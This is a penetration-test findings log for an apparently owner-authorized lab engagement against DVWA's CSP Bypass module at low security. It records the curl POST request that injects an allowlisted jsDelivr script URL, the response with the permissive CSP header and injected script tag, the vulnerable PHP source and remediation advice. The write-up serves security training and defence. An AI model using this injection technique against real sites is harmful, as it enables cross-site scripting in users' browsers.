# Findings Log — DVWA Content Security Policy (CSP) Bypass, Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Content Security Policy (CSP) Bypass
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — CSP allowlist includes attacker-hostable script sources
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csp/
- Timestamp: 2026-08-18T11:11:48Z
- Description: LOW reflects a user-supplied script URL into the page and the CSP explicitly trusts jsDelivr and unpkg. Posting an allowed jsDelivr URL caused the page to emit a live external `<script src=...>` element under the trusted allowlist.
- Evidence:
  - Command: admin authenticated through Kali curl via Burp, security set to low, then POST `/dvwa/vulnerabilities/csp/?proof=csplow20260818` with `include=https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js`
  - Output: response contained the injected trusted script tag.
  - Request/Response:

```http
POST /dvwa/vulnerabilities/csp/?proof=csplow20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=rm8q5ipk3uebml629m5s0a7c9o; security=low
Content-Type: application/x-www-form-urlencoded

include=https%3A%2F%2Fcdn.jsdelivr.net%2Fgh%2Fdigininja%2Fcsp_bypass%2Falert.js
```

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com www.toptal.com example.com code.jquery.com https://ssl.google-analytics.com unpkg.com cdn.jsdelivr.net digi.ninja ;
...
<script src='https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js'></script>
```
- Impact: A user who can supply a URL to attacker-controlled content on an allowed CDN can execute arbitrary JavaScript in the application origin.
- Remediation: Do not reflect arbitrary script URLs; keep CSP allowlists minimal and limited to origins you fully control, ideally with integrity/nonces instead of broad host trust.
- Vulnerable code:

```php
$headerCSP = "Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com www.toptal.com example.com code.jquery.com https://ssl.google-analytics.com unpkg.com cdn.jsdelivr.net digi.ninja ;";
...
if (isset ($_POST['include'])) {
$page['body'] .= "
	<script src='" . $_POST['include'] . "'></script>
";
}
```
- Why it is vulnerable: The page both trusts third-party script origins and lets attacker-controlled input choose the script URL, defeating the purpose of the CSP.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\csp\source\low.php`
